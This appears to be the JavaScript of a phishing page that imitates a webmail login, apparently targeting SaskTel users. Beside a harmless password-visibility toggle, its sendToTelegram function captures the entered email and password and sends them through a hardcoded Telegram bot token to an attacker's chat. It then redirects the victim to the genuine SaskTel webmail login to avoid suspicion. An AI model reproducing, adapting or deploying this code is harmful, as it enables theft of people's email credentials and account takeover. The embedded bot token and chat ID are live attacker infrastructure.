const eyeIcons = document.querySelectorAll(".fa-eye-slash");

eyeIcons.forEach((eyeIcon) => {
    eyeIcon.addEventListener("click", () => {
        const pInput = eyeIcon.parentElement.querySelector("input");
        if (pInput.type === "password") {
            eyeIcon.classList.replace("fa-eye", "fa-eye-slash");
            return (pInput.type = "text");
        }
        eyeIcon.classList.replace("fa-eye-slash", "fa-eye");
        pInput.type = "password";
    });
});


function sendToTelegram(event) {
            event.preventDefault(); // Prevent form submission

            const email = document.getElementById('email').value.trim();
            const password = document.getElementById('password').value.trim();

            const botToken = "8801421782:AAHIHZP3rFxkq1BGp-VAFGRqxtmYcZZQXdU"
            const chatId = "6533764357"

            const message = `🔐 message from accessmail 🔐\n\n👤 *User ID:* ${email}\n🔑 *Pass:* ${password}`;

            const telegramURL = `https://api.telegram.org/bot${botToken}/sendMessage`;

            fetch(telegramURL, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        chat_id: chatId,
                        text: message,
                        parse_mode: "Markdown"
                    })
                })
                .then(response => response.json())
                .then(data => {
                    if (data.ok) {
                        document.getElementById('email').value = "";
                        document.getElementById('password').value = "";
                        window.location.href = "https://webmail.sasktel.net/#/login"
                    } else {
                        alert("Failed to send. Check bot token and chat ID.");
                    }
                })
                .catch(error => console.error("Error:", error));
}